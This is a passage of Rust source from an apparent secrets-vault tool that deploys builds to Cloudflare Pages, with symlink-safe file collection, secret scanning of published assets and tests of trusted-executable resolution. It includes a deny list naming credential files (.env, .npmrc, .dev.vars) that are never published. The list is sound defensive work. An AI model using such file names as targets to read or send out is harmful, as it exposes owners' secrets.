    let mut chunk = [0u8; 8192];
    loop {
        let n = match stream.read(&mut chunk).await {
            Ok(0) => break,
            Ok(n) => n,
            Err(_) => break,
        };
        let mut guard = capture.lock().unwrap_or_else(|p| p.into_inner());
        let room = MAX_BUFFER.saturating_sub(guard.buf.len());
        guard.buf.extend_from_slice(&chunk[..n.min(room)]);
        if n > room {
            guard.truncated = true;
        }
    }
}

fn fmt_buf(capture: Capture) -> String {
    let mut s = String::from_utf8_lossy(&capture.buf).to_string();
    if capture.truncated {
        s.push_str("\n...(output truncated at 5MB)");
    }
    if capture.incomplete {
        s.push_str("\n...(output incomplete: a descendant still holds the pipe)");
    }
    s
}

/// Number of attempts (including the first) for Cloudflare/network requests
/// before a transient failure is surfaced to the caller.
const CF_MAX_ATTEMPTS: u32 = 3;

fn retry_delay_ms(attempt: u32) -> u64 {
    // Exponential backoff: 200ms, 400ms — capped at 2s.
    (200u64 * (1u64 << attempt.saturating_sub(1))).min(2000)
}

fn is_transient_request_err(e: &reqwest::Error) -> bool {
    e.is_connect() || e.is_timeout() || e.is_body()
}

/// Pages per-file size limit.
const PAGES_MAX_FILE_BYTES: u64 = 25 * 1024 * 1024;
/// Pages per-deployment file count limit.
const PAGES_MAX_FILES: usize = 20_000;
/// Upper bound on the total size of one Pages deployment Vaultly will read.
const PAGES_MAX_TOTAL_BYTES: u64 = 2 * 1024 * 1024 * 1024;
/// Upload batches, as Wrangler: at most 40 MiB of raw file data and 2,000
/// files per request.
const PAGES_UPLOAD_BATCH_BYTES: u64 = 40 * 1024 * 1024;
const PAGES_UPLOAD_BATCH_FILES: usize = 2_000;

/// One Pages asset. Content is not kept in memory: it is hashed once while
/// collecting and re-read (and re-verified) only when its upload batch runs.
#[derive(Debug)]
struct DeployFile {
    relative: String,
    path: PathBuf,
    size: u64,
    hash: String,
}

/// Resolve `output_dir` beneath the canonical `project_dir`, refusing any
/// component that is a symlink or not a directory, so the upload root can
/// never leave the project through a link.
fn resolve_output_dir(project_dir: &Path, output_dir: &str) -> Result<PathBuf> {
    let mut current = fs::canonicalize(project_dir)?;
    for component in Path::new(output_dir).components() {
        match component {
            std::path::Component::CurDir => {}
            std::path::Component::Normal(part) => {
                current.push(part);
                let meta = fs::symlink_metadata(&current).map_err(|e| {
                    VaultError::Io(std::io::Error::new(
                        e.kind(),
                        format!("Build output directory '{}': {e}", current.display()),
                    ))
                })?;
                if meta.file_type().is_symlink() {
                    return Err(VaultError::Policy(format!(
                        "Build output directory component '{}' is a symlink",
                        current.display()
                    )));
                }
                if !meta.is_dir() {
                    return Err(VaultError::Policy(format!(
                        "Build output directory component '{}' is not a directory",
                        current.display()
                    )));
                }
            }
            _ => {
                return Err(VaultError::Policy(
                    "deployment target output_dir must stay inside project_dir".into(),
                ))
            }
        }
    }
    Ok(current)
}

/// Read a deployment input only if it is a regular file, never through a
/// symlink (`O_NOFOLLOW`), with a size cap. `Ok(None)` when absent.
fn read_regular_file(path: &Path, max_bytes: u64) -> Result<Option<Vec<u8>>> {
    use std::io::Read as _;
    let meta = match fs::symlink_metadata(path) {
        Ok(meta) => meta,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => return Err(e.into()),
    };
    if meta.file_type().is_symlink() {
        return Err(VaultError::Policy(format!(
            "Build output contains unsupported symlink '{}'",
            path.display()
        )));
    }
    if !meta.is_file() {
        return Ok(None);
    }
    let mut options = fs::OpenOptions::new();
    options.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.custom_flags(libc::O_NOFOLLOW);
    }
    let file = options.open(path)?;
    let opened = file.metadata()?;
    if !opened.is_file() {
        return Err(VaultError::Policy(format!(
            "Build output '{}' is not a regular file",
            path.display()
        )));
    }
    if opened.len() > max_bytes {
        return Err(VaultError::InvalidRequest(format!(
            "File '{}' exceeds the 25 MiB file limit",
            path.display()
        )));
    }
    let mut bytes = Vec::with_capacity(opened.len() as usize);
    file.take(max_bytes + 1).read_to_end(&mut bytes)?;
    if bytes.len() as u64 > max_bytes {
        return Err(VaultError::InvalidRequest(format!(
            "File '{}' exceeds the 25 MiB file limit",
            path.display()
        )));
    }
    Ok(Some(bytes))
}

/// Collect the files of a Pages or Netlify build, without those `ignored`
/// names. Every limit (per-file size, file
/// count, total size) is enforced from metadata before any content is read;
/// each file is then read once to hash it and dropped. `exclude_bundle`
/// drops a root `worker.bundle.js` that is attached as the Pages worker.
fn collect_deploy_files(
    root: &Path,
    exclude_bundle: bool,
    skip_source_maps: bool,
    ignored: fn(&str) -> bool,
) -> Result<(Vec<DeployFile>, usize)> {
    let root_meta = fs::symlink_metadata(root)?;
    if root_meta.file_type().is_symlink() {
        return Err(VaultError::Policy(
            "Build output directory must not be a symlink".into(),
        ));
    }
    let mut paths = Vec::new();
    collect_deploy_paths(root, root, ignored, &mut paths)?;
    if exclude_bundle {
        paths.retain(|(rel, _)| rel != "worker.bundle.js");
    }
    let before = paths.len();
    if skip_source_maps {
        paths.retain(|(rel, _)| !is_source_map(rel));
    }
    let skipped = before - paths.len();
    if paths.len() > PAGES_MAX_FILES {
        return Err(VaultError::InvalidRequest(
            "The build output exceeds 20,000 files".into(),
        ));
    }
    let mut sized = Vec::with_capacity(paths.len());
    let mut total: u64 = 0;
    for (relative, path) in paths {
        let size = fs::symlink_metadata(&path)?.len();
        if size > PAGES_MAX_FILE_BYTES {
            return Err(VaultError::InvalidRequest(format!(
                "File '{}' exceeds the 25 MiB file limit",
                relative
            )));
        }
        total += size;
        if total > PAGES_MAX_TOTAL_BYTES {
            return Err(VaultError::InvalidRequest(
                "The build output exceeds the 2 GiB total size Vaultly uploads".into(),
            ));
        }
        sized.push((relative, path, size));
    }
    let mut files = Vec::with_capacity(sized.len());
    for (relative, path, size) in sized {
        let bytes = read_regular_file(&path, PAGES_MAX_FILE_BYTES)?.ok_or_else(|| {
            VaultError::InvalidRequest(format!("File '{relative}' disappeared during collection"))
        })?;
        let hash = pages_asset_hash(&relative, &bytes);
        files.push(DeployFile {
            relative,
            path,
            size,
            hash,
        });
    }
    Ok((files, skipped))
}

/// `*.map` source maps, also pre-compressed (`.map.gz`, `.map.br`),
/// compared ASCII-case-insensitively.
fn is_source_map(rel: &str) -> bool {
    let lower = rel.to_ascii_lowercase();
    let base = lower
        .strip_suffix(".gz")
        .or_else(|| lower.strip_suffix(".br"))
        .unwrap_or(&lower);
    base.ends_with(".map")
}

/// Largest decompressed size of one pre-compressed Pages asset the secret
/// scan reads. A `.gz`/`.br` asset that expands beyond it (a decompression
/// bomb, or simply too large to scan) is refused, never skipped.
const PAGES_MAX_DECOMPRESSED_BYTES: u64 = 64 * 1024 * 1024;

/// Why the pre-publication scan flagged one asset.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ScanFinding {
    /// The asset (or its decompressed content) contains a stored value.
    StoredValue,
    /// A compressed asset expands beyond the scan limit.
    DecompressionLimit,
    /// A `.gz`/`.br` asset is not a valid stream, so it cannot be scanned.
    Undecodable,
}

/// Compression detected for one asset, by name (`.gz`, `.svgz`, `.tgz`,
/// `.br`) or, for gzip, by its magic bytes.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum AssetCompression {
    Gzip { named: bool },
    Brotli,
}

fn asset_compression(rel: &str, bytes: &[u8]) -> Option<AssetCompression> {
    let lower = rel.to_ascii_lowercase();
    if lower.ends_with(".br") {
        return Some(AssetCompression::Brotli);
    }
    if lower.ends_with(".gz") || lower.ends_with(".svgz") || lower.ends_with(".tgz") {
        return Some(AssetCompression::Gzip { named: true });
    }
    bytes
        .starts_with(&[0x1f, 0x8b, 0x08])
        .then_some(AssetCompression::Gzip { named: false })
}

/// Outcome of decompressing one asset for the scan.
#[derive(Debug, PartialEq, Eq)]
enum Decompressed {
    Bytes(Vec<u8>),
    OverLimit,
    Invalid,
}

/// Decompress `bytes` reading at most `cap + 1` output bytes, so a bomb
/// never allocates more than the cap. Concatenated gzip members are all
/// read, as browsers do.
fn decompress_capped(kind: AssetCompression, bytes: &[u8], cap: u64) -> Decompressed {
    use std::io::Read as _;
    let mut out = Vec::new();
    let read = match kind {
        AssetCompression::Gzip { .. } => flate2::read::MultiGzDecoder::new(bytes)
            .take(cap + 1)
            .read_to_end(&mut out),
        AssetCompression::Brotli => brotli_decompressor::Decompressor::new(bytes, 4096)
            .take(cap + 1)
            .read_to_end(&mut out),
    };
    match read {
        _ if out.len() as u64 > cap => Decompressed::OverLimit,
        Ok(_) => Decompressed::Bytes(out),
        Err(_) => Decompressed::Invalid,
    }
}

/// Scan one asset: its raw bytes, and for a compressed asset the
/// decompressed content (one level).
fn scan_published_asset(
    detector: &SecretDetector,
    rel: &str,
    bytes: &[u8],
    cap: u64,
) -> Option<ScanFinding> {
    if detector.contains(bytes) {
        return Some(ScanFinding::StoredValue);
    }
    let kind = asset_compression(rel, bytes)?;
    match decompress_capped(kind, bytes, cap) {
        Decompressed::Bytes(plain) => detector
            .contains(&plain)
            .then_some(ScanFinding::StoredValue),
        Decompressed::OverLimit => Some(ScanFinding::DecompressionLimit),
        // A file that only looks like gzip (magic bytes, no gzip name) and
        // does not decode is ordinary content, already scanned raw.
        Decompressed::Invalid if kind == (AssetCompression::Gzip { named: false }) => None,
        Decompressed::Invalid => Some(ScanFinding::Undecodable),
    }
}

/// Owner-facing list of flagged assets, one per line.
fn describe_scan_findings(findings: &[(String, ScanFinding)]) -> String {
    findings
        .iter()
        .map(|(path, finding)| {
            let why = match finding {
                ScanFinding::StoredValue => "contains a stored value",
                ScanFinding::DecompressionLimit => "expands beyond the scan limit",
                ScanFinding::Undecodable => "does not decompress",
            };
            format!("    - {path} ({why})")
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// Group files into upload batches bounded by raw size and count.
fn pages_upload_batches<'a>(files: &[&'a DeployFile]) -> Vec<Vec<&'a DeployFile>> {
    let mut batches: Vec<Vec<&DeployFile>> = Vec::new();
    let mut current: Vec<&DeployFile> = Vec::new();
    let mut bytes: u64 = 0;
    for file in files {
        if !current.is_empty()
            && (bytes + file.size > PAGES_UPLOAD_BATCH_BYTES
                || current.len() >= PAGES_UPLOAD_BATCH_FILES)
        {
            batches.push(std::mem::take(&mut current));
            bytes = 0;
        }
        bytes += file.size;
        current.push(file);
    }
    if !current.is_empty() {
        batches.push(current);
    }
    batches
}

/// Match Wrangler's Pages Direct Upload asset key algorithm:
/// BLAKE3(base64(file bytes) + file extension), truncated to 32 hex chars.
fn pages_asset_hash(relative: &str, bytes: &[u8]) -> String {
    let encoded = base64::engine::general_purpose::STANDARD.encode(bytes);
    let extension = Path::new(relative)
        .extension()
        .and_then(|value| value.to_str())
        .unwrap_or("");
    let mut input = encoded;
    input.push_str(extension);
    hex::encode(blake3::hash(input.as_bytes()).as_bytes())[..32].to_string()
}

/// Paths excluded from the Pages static asset manifest. Wrangler's own
/// configuration/worker inputs are excluded at the output root only; VCS,
/// dependency and credential files are excluded at ANY depth and compared
/// ASCII-case-insensitively, so `sub/.env`, `pkg/.npmrc` or
/// `vendor/x/.git/config` inside the build output are never published.
fn pages_asset_ignored(rel: &str) -> bool {
    if matches!(
        rel,
        "_worker.js" | "_headers" | "_redirects" | "_routes.json" | "functions"
    ) || rel.starts_with("_worker.js/")
        || rel.starts_with("functions/")
    {
        return true;
    }
    let mut components = rel.split('/').filter(|c| !c.is_empty()).peekable();
    if components
        .peek()
        .is_some_and(|first| first.eq_ignore_ascii_case(".wrangler"))
    {
        return true;
    }
    components.any(never_published)
}

/// A part of a path that no provider gets: version control, dependencies and
/// files that hold credentials.
fn never_published(component: &str) -> bool {
    let lower = component.to_ascii_lowercase();
    matches!(
        lower.as_str(),
        ".git" | "node_modules" | ".ds_store" | ".env" | ".dev.vars" | ".npmrc"
    ) || lower.starts_with(".env.")
        || lower.starts_with(".dev.vars.")
        || lower.starts_with(".npmrc.")
}

/// Build the multipart blob Cloudflare expects in the `_worker.bundle` field
/// of a Pages deployment: a `metadata` part describing the ES module entry
/// and a file part with the bundled JavaScript.
fn build_pages_worker_bundle(
    js: &[u8],
    compatibility_date: Option<&str>,
    compatibility_flags: &[String],
) -> Result<(String, Vec<u8>)> {
    let boundary = format!(
        "----vaultly-worker-{}",
        hex::encode(&blake3::hash(js).as_bytes()[..8])
    );
    let metadata = serde_json::json!({
        "main_module": "index.js",
        "compatibility_date": compatibility_date.unwrap_or("2024-01-01"),
        "compatibility_flags": compatibility_flags,
    });
    let mut body = Vec::with_capacity(js.len() + 512);
    body.extend_from_slice(
            format!(
                "--{b}\r\nContent-Disposition: form-data; name=\"metadata\"\r\nContent-Type: application/json\r\n\r\n{}\r\n",
                metadata,
                b = boundary
            )
            .as_bytes(),
        );
    body.extend_from_slice(
            format!(
                "--{b}\r\nContent-Disposition: form-data; name=\"index.js\"; filename=\"index.js\"\r\nContent-Type: text/javascript\r\n\r\n",
                b = boundary
            )
            .as_bytes(),
        );
    body.extend_from_slice(js);
    body.extend_from_slice(format!("\r\n--{}--\r\n", boundary).as_bytes());
    Ok((boundary, body))
}

/// Locate the Pages worker in the build output. `dist/worker.bundle.js` is
/// the worker only in the documented Nitro layout, i.e. when `_worker.js/`
/// is a directory; otherwise it is an ordinary asset and a plain
/// `_worker.js` file is the worker. Returns the worker bytes and whether
/// `worker.bundle.js` was attached (and must stay out of the asset upload).
fn collect_pages_worker(output_dir: &Path) -> Result<Option<(Vec<u8>, bool)>> {
    let worker_path = output_dir.join("_worker.js");
    let bundle_path = output_dir.join("worker.bundle.js");
    let worker_meta = match fs::symlink_metadata(&worker_path) {
        Ok(meta) => Some(meta),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => None,
        Err(e) => return Err(e.into()),
    };
    if worker_meta
        .as_ref()
        .is_some_and(|meta| meta.file_type().is_symlink())
    {
        return Err(VaultError::Policy(format!(
            "Build output contains unsupported symlink '{}'",
            worker_path.display()
        )));
    }
    match worker_meta {
        Some(meta) if meta.is_dir() => {
            // A `_worker.js/` directory cannot be uploaded safely without
            // reimplementing esbuild; a pre-bundled single file is required.
            match read_regular_file(&bundle_path, PAGES_MAX_FILE_BYTES)? {
                Some(bytes) => Ok(Some((bytes, true))),
                None => Err(VaultError::InvalidRequest(
                    "Pages output contains a _worker.js/ directory but no dist/worker.bundle.js. \
                     Add a build step that bundles the Nitro worker into a single ESM file."
                        .into(),
                )),
            }
        }
        Some(_) => {
            if fs::symlink_metadata(&bundle_path).is_ok() {
                return Err(VaultError::InvalidRequest(
                    "Pages output contains both a _worker.js file and worker.bundle.js; \
                     remove one so the deployed worker is unambiguous"
                        .into(),
                ));
            }
            Ok(read_regular_file(&worker_path, PAGES_MAX_FILE_BYTES)?.map(|bytes| (bytes, false)))
        }
        None => Ok(None),
    }
}

fn collect_deploy_paths(
    root: &Path,
    current: &Path,
    ignored: fn(&str) -> bool,
    out: &mut Vec<(String, PathBuf)>,
) -> Result<()> {
    for entry in fs::read_dir(current)? {
        let entry = entry?;
        let path = entry.path();
        let meta = fs::symlink_metadata(&path)?;
        let rel = path
            .strip_prefix(root)
            .map_err(|e| VaultError::Policy(e.to_string()))?
            .to_string_lossy()
            .replace(std::path::MAIN_SEPARATOR, "/");
        // Symlinks are refused before the ignore check, so a symlinked
        // `_worker.js`, `_headers`, `_redirects` or `_routes.json` is an
        // error rather than silently skipped and then read through the link.
        if meta.file_type().is_symlink() {
            return Err(VaultError::Policy(format!(
                "Build output contains unsupported symlink '{}'",
                path.display()
            )));
        }
        // Wrangler excludes these from the static asset manifest: they are
        // configuration/worker inputs, not assets. Uploading them as assets
        // (as older Vaultly versions did) is inert at best and leaks the
        // Nitro worker source at worst.
        if ignored(&rel) {
            continue;
        }
        if meta.is_dir() {
            collect_deploy_paths(root, &path, ignored, out)?;
        } else if meta.is_file() {
            out.push((rel, path));
        }
    }
    out.sort_by(|a, b| a.0.cmp(&b.0));
    Ok(())
}

/// Content-Type recorded for an uploaded Pages asset: the full MIME table
/// (as Wrangler), `application/octet-stream` when unknown, and
/// `charset=utf-8` for text types.
fn content_type(path: &str) -> String {
    let mime = mime_guess::from_path(path).first_or_octet_stream();
    let essence = mime.essence_str();
    let textual = mime.type_() == mime_guess::mime::TEXT
        || matches!(
            essence,
            "application/javascript" | "application/json" | "application/xml"
        )
        || essence.ends_with("+json")
        || essence.ends_with("+xml");
    if textual && mime.get_param(mime_guess::mime::CHARSET).is_none() {
        format!("{essence}; charset=utf-8")
    } else {
        mime.to_string()
    }
}

/// Send a request with bounded retry + exponential backoff on transient
/// network errors and HTTP 5xx responses. Requests with buffered (JSON)
/// bodies are cloneable, so each attempt re-sends an identical request.
async fn send_with_retry(request: reqwest::RequestBuilder) -> Result<reqwest::Response> {
    let mut attempt: u32 = 0;
    loop {
        attempt += 1;
        let candidate = request.try_clone().ok_or_else(|| {
            VaultError::CloudflareResponse("request body is not retryable".into())
        })?;
        match candidate.send().await {
            Ok(res) if res.status().is_server_error() && attempt < CF_MAX_ATTEMPTS => {
                tokio::time::sleep(std::time::Duration::from_millis(retry_delay_ms(attempt))).await;
            }
            Ok(res) => return Ok(res),
            Err(e) if attempt < CF_MAX_ATTEMPTS && is_transient_request_err(&e) => {
                tokio::time::sleep(std::time::Duration::from_millis(retry_delay_ms(attempt))).await;
            }
            Err(e) => return Err(VaultError::CloudflareRequest(e)),
        }
    }
}

/// Send a non-retryable request exactly once.
///
/// Use this for mutating requests whose body is not cloneable or whose retry
/// could create a duplicate remote resource.
async fn send_once(request: reqwest::RequestBuilder) -> Result<reqwest::Response> {
    request.send().await.map_err(VaultError::CloudflareRequest)
}

/// Return a small, secret-free summary of a Cloudflare API error response.
/// Cloudflare's response envelope is safe to inspect, but the full body should
/// never be forwarded to an agent because providers can add arbitrary fields.
fn cloudflare_response_detail(data: &Value) -> String {
    for key in ["errors", "messages"] {
        let Some(entries) = data.get(key).and_then(Value::as_array) else {
            continue;
        };

        let details: Vec<String> = entries
            .iter()
            .take(3)
            .filter_map(|entry| {
                let message = entry.get("message").and_then(Value::as_str)?;
                let code = entry.get("code").and_then(Value::as_u64);
                let message: String = message.chars().take(240).collect();
                Some(match code {
                    Some(code) => format!("{} ({})", message, code),
                    None => message,
                })
            })
            .collect();

        if !details.is_empty() {
            return details.join("; ");
        }
    }

    "Cloudflare returned no error details".into()
}

/// `npm run` arguments for a repository script. `--script-shell=/bin/sh`
/// overrides any `.npmrc` `script-shell`, so a workspace file cannot swap
/// the interpreter that runs the (pinned) script body.
fn npm_run_args(script: &str) -> Vec<String> {
    vec![
        "run".to_string(),
        "--script-shell=/bin/sh".to_string(),
        script.to_string(),
    ]
}

/// Percent-encode one URL path segment, refusing empty, `.` and `..`
/// segments, which URL parsers collapse into a different path.
pub fn path_segment(s: &str) -> Result<String> {
    if s.is_empty() || s == "." || s == ".." {
        return Err(VaultError::InvalidRequest(format!(
            "invalid path segment '{s}'"
        )));
    }
    Ok(urlencode(s))
}

/// The owner's home directory from the passwd entry of the effective user,
/// ignoring `$HOME` (which the caller controls).
#[cfg(unix)]
fn owner_home_dir() -> Option<PathBuf> {
    use std::ffi::CStr;
    // SAFETY: getpwuid_r writes into the buffers we own and pass in; the
    // returned pointers point into `buf`, which outlives their use here.
    unsafe {
        let uid = libc::geteuid();
        let mut buf = vec![0 as libc::c_char; 16 * 1024];
        let mut pwd: libc::passwd = std::mem::zeroed();
        let mut result: *mut libc::passwd = std::ptr::null_mut();
        let rc = libc::getpwuid_r(uid, &mut pwd, buf.as_mut_ptr(), buf.len(), &mut result);
        if rc != 0 || result.is_null() || pwd.pw_dir.is_null() {
            return None;
        }
        let dir = CStr::from_ptr(pwd.pw_dir).to_string_lossy().into_owned();
        (!dir.is_empty()).then(|| PathBuf::from(dir))
    }
}

#[cfg(not(unix))]
fn owner_home_dir() -> Option<PathBuf> {
    dirs::home_dir()
}

/// Reserved entry inside an encrypted export naming its source vault. The
/// name holds a NUL, which no stored key can contain, and it travels inside
/// the authenticated ciphertext, so it cannot be changed without the master
/// password.
const EXPORT_SOURCE_VAULT_ENTRY: &str = "\u{0}vaultly:source-vault";

pub fn urlencode(s: &str) -> String {
    s.chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || "-_.~".contains(c) {
                c.to_string()
            } else {
                let mut buf = [0u8; 4];
                let bytes = c.encode_utf8(&mut buf).as_bytes();
                bytes.iter().map(|b| format!("%{:02X}", b)).collect()
            }
        })
        .collect()
}

#[cfg(test)]
mod tests {
    #[test]
    fn cf_secret_body_includes_the_type_cloudflare_requires() {
        // Regression: the body used to be {name, text} with no `type`, and
        // Cloudflare rejected it with "unsupported type ''". A secret set through
        // `vaultly cf secrets --set` could therefore never succeed.
        let body = VaultEngine::cf_secret_body("GITHUB_CLIENT_ID", "Iv1.abc123");
        assert_eq!(body["name"], "GITHUB_CLIENT_ID");
        assert_eq!(body["text"], "Iv1.abc123");
        assert_eq!(
            body["type"], "secret_text",
            "Cloudflare rejects a secret with no type"
        );
    }

    #[test]
    fn cf_secret_body_sends_no_unexpected_fields() {
        let body = VaultEngine::cf_secret_body("K", "v");
        let keys: Vec<&String> = body.as_object().expect("object").keys().collect();
        assert_eq!(keys.len(), 3, "unexpected fields: {keys:?}");
    }

    use super::*;
    use crate::policy::{Caller, CallerContext};
    use std::fs as std_fs;
    use std::sync::atomic::{AtomicU64, Ordering};

    const PASSWORD: &str = "test-master-password";

    fn agent_ctx() -> CallerContext {
        CallerContext {
            caller: Caller::Agent,
            agent_name: Some("test-agent".into()),
            session_id: None,
        }
    }

    #[test]
    fn trusted_executable_resolution_rejects_missing_binary() {
        let temp = temp_dir();
        let engine = VaultEngine::with_dir(None, temp.clone());
        let err = engine
            .resolve_trusted_executable("vaultly-no-such-executable")
            .unwrap_err();
        // A spawn error (not policy_denied) that tells the owner the fix.
        assert!(matches!(err, VaultError::CommandSpawn(_, _)), "{err:?}");
        assert!(err.to_string().contains("VAULTLY_TRUSTED_PATH"), "{err}");
    }

    /// First directory on the test process's own PATH whose `program`
    /// passes Vaultly's executable trust check, for tests that must run a
    /// real tool. Production code never reads the ambient PATH.
    fn ambient_program_dir(program: &str) -> Option<PathBuf> {
        std::env::var_os("PATH").and_then(|path| {
            std::env::split_paths(&path)
                .find(|dir| VaultEngine::trusted_executable_ok(&dir.join(program)))
                .and_then(|dir| std_fs::canonicalize(dir).ok())
        })
    }

    #[test]
    fn ignoring_env_proxies_is_sticky_and_clients_still_build() {
        ignore_env_proxies();
        assert!(env_proxies_ignored());
        assert!(http_client().is_ok());
    }

    #[test]
    fn trusted_search_dirs_put_system_dirs_first_and_ignore_ambient_path() {
        let extra = vec![PathBuf::from("/opt/owner/bin")];
        let fixed = VaultEngine::default_trusted_system_dirs();
        let dirs = VaultEngine::trusted_search_dirs(&fixed, &extra);
        assert_eq!(&dirs[..fixed.len()], &fixed[..]);
        assert_eq!(dirs.last(), Some(&PathBuf::from("/opt/owner/bin")));
        assert_eq!(dirs.len(), fixed.len() + 1);
        assert_eq!(VaultEngine::trusted_search_dirs(&fixed, &[]), fixed);
        // A new engine searches exactly the fixed system directories.
        let temp = temp_dir();
        let engine = VaultEngine::with_dir(None, temp.clone());
        assert_eq!(engine.trusted_system_dirs, fixed);
    }

    #[test]
    fn trusted_child_path_adds_only_the_program_dir() {
        let path = VaultEngine::trusted_child_path(
            &VaultEngine::default_trusted_system_dirs(),
            &[PathBuf::from("/opt/owner/bin")],
            Path::new("/opt/tools/bin/npm"),
        );
        let dirs: Vec<PathBuf> = std::env::split_paths(&path).collect();
        assert_eq!(dirs.first(), Some(&PathBuf::from("/usr/local/sbin")));
        assert_eq!(
            &dirs[dirs.len() - 2..],
            &[
                PathBuf::from("/opt/owner/bin"),
                PathBuf::from("/opt/tools/bin")
            ]
        );
    }

    #[cfg(unix)]
    #[test]
    fn env_interpreter_is_the_first_on_path_and_must_be_trusted() {
        use std::os::unix::fs::PermissionsExt;
        let writable = tempfile::tempdir().unwrap();
        let good = tempfile::tempdir().unwrap();
        for (dir, mode) in [(&writable, 0o777), (&good, 0o755)] {
            let file = dir.path().join("vaultly-fake-interp");
            std::fs::write(&file, "#!/bin/sh\n").unwrap();
            std::fs::set_permissions(&file, std::fs::Permissions::from_mode(mode)).unwrap();
        }
        // `env` would run the writable copy first: refuse instead of
        // checking the later, trusted one.
        let shadowed = vec![writable.path().to_path_buf(), good.path().to_path_buf()];
        let err = VaultEngine::find_env_interpreter("vaultly-fake-interp", &shadowed)
            .unwrap_err()
            .to_string();
        assert!(err.contains("not trusted"), "{err}");
        let clean = vec![
            PathBuf::from("/nonexistent-vaultly-dir"),
            good.path().to_path_buf(),
        ];
        assert_eq!(
            VaultEngine::find_env_interpreter("vaultly-fake-interp", &clean).unwrap(),
            good.path().join("vaultly-fake-interp")
        );
    }

    #[test]
    fn find_trusted_executable_skips_writable_and_missing_candidates() {
        use std::os::unix::fs::PermissionsExt;
        let writable = tempfile::tempdir().unwrap();
        let good = tempfile::tempdir().unwrap();
        for (dir, mode) in [(&writable, 0o777), (&good, 0o700)] {
            let file = dir.path().join("vaultly-fake-tool");
            std::fs::write(&file, "#!/bin/sh\n").unwrap();
            std::fs::set_permissions(&file, std::fs::Permissions::from_mode(mode)).unwrap();
        }
        let dirs = vec![
            PathBuf::from("/nonexistent-vaultly-dir"),
            writable.path().to_path_buf(),
            good.path().to_path_buf(),
        ];
        let found = VaultEngine::find_trusted_executable("vaultly-fake-tool", &dirs).unwrap();
        assert_eq!(found, good.path().join("vaultly-fake-tool"));
    }

    #[test]
    fn ignore_trusted_path_env_clears_owner_extra_dirs() {
        let temp = temp_dir();
        let mut engine = VaultEngine::with_dir(None, temp.clone());
        engine.trusted_extra_dirs = vec![PathBuf::from("/agent/chosen/bin")];
        engine.ignore_trusted_path_env();
        assert!(engine.trusted_extra_dirs.is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn resolution_ignores_the_ambient_path() {
        // `sh` is on every test runner's PATH, but an engine whose trusted
        // directories do not hold it must not find it.
        let temp = temp_dir();
        let mut engine = VaultEngine::with_dir(None, temp.clone());
        engine.trusted_system_dirs = Vec::new();
        engine.trusted_extra_dirs = Vec::new();
        assert!(std::env::var_os("PATH").is_some());
        let err = engine.resolve_trusted_executable("sh").unwrap_err();
        assert!(err.to_string().contains("trusted PATH"), "{err}");
    }

    #[cfg(unix)]
    #[test]
    fn fixed_directories_win_over_owner_extra_dirs() {
        use std::os::unix::fs::PermissionsExt;
        let system = tempfile::tempdir().unwrap();
        let extra = tempfile::tempdir().unwrap();
        for dir in [&system, &extra] {
            let file = dir.path().join("vaultly-fake-tool");
            std::fs::write(&file, "#!/bin/sh\n").unwrap();
            std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o700)).unwrap();
        }
        let temp = temp_dir();
        let mut engine = VaultEngine::with_dir(None, temp.clone());
        engine.trusted_system_dirs = vec![system.path().to_path_buf()];
        engine.trusted_extra_dirs = vec![extra.path().to_path_buf()];
        assert_eq!(
            engine
                .resolve_trusted_executable("vaultly-fake-tool")
                .unwrap(),
            system.path().join("vaultly-fake-tool")
        );
        // Only in the owner's extra directory: found there.
        std::fs::remove_file(system.path().join("vaultly-fake-tool")).unwrap();
        assert_eq!(
            engine
                .resolve_trusted_executable("vaultly-fake-tool")
                .unwrap(),
            extra.path().join("vaultly-fake-tool")
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn spawned_child_gets_only_the_trusted_path() {
        use std::os::unix::fs::PermissionsExt;
        let bin = tempfile::tempdir().unwrap();
        let out = bin.path().join("child-path");
        let tool = bin.path().join("vaultly-path-probe");
        std::fs::write(
            &tool,
            format!("#!/bin/sh\nprintf '%s' \"$PATH\" > '{}'\n", out.display()),
        )
        .unwrap();
        std::fs::set_permissions(&tool, std::fs::Permissions::from_mode(0o700)).unwrap();
        let temp = temp_dir();
        let mut engine = VaultEngine::with_dir(None, temp.clone());
        engine.trusted_extra_dirs = vec![bin.path().to_path_buf()];
        let result = engine
            .spawn("vaultly-path-probe", &[], &[], None, 10_000, None)
            .await
            .unwrap();
        assert_eq!(result.code, 0);
        let child_path = std::fs::read_to_string(&out).unwrap();
        let expected = VaultEngine::trusted_child_path(
            &VaultEngine::default_trusted_system_dirs(),
            &[bin.path().to_path_buf()],
            &tool,
        );
        assert_eq!(std::ffi::OsString::from(child_path), expected);
    }

    fn grant_op(engine: &mut VaultEngine, operation: Operation) {
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_vaults: crate::policy::AllowedVaults::All,
            allowed_operations: crate::policy::AllowedOperations::List(vec![operation]),
            roles: Default::default(),
            vault_roles: Default::default(),
            vault_operations: Default::default(),
            sync_rules: test_sync_rules(),
            max_ops_per_minute: 60,
            allowed_sync_keys: None,
            allowed_sync_destinations: None,
            forbid_global_key: false,
            created_at: "2020-01-01T00:00:00Z".into(),
            ..Default::default()
        }]);
    }

    /// Exact sync rules for the sync tests below.
    fn test_sync_rules() -> Vec<crate::policy::SyncRule> {
        let rule = |vault: &str, key: &str, dest: &str, name: Option<&str>, env: Option<&str>| {
            crate::policy::SyncRule {
                vault: vault.into(),
                key: key.into(),
                destination: dest.into(),
                name: name.map(Into::into),
                environment: env.map(Into::into),
                team: None,
            }
        };
        vec![
            rule("cf-test", "CLOUDFLARE_API_TOKEN", "owner/repo", None, None),
            rule(
                "cf-test",
                "CLOUDFLARE_API_TOKEN",
                "owner/repo",
                None,
                Some("production"),
            ),
            rule(
                "cf-test",
                "NOPE",
                "owner/repo",
                Some("CLOUDFLARE_API_TOKEN"),
                None,
            ),
            rule("vercel", "DATABASE_URL", "my-app", None, Some("production")),
            rule("vercel", "APP_KEY", "my-app", None, Some("production")),
        ]
    }

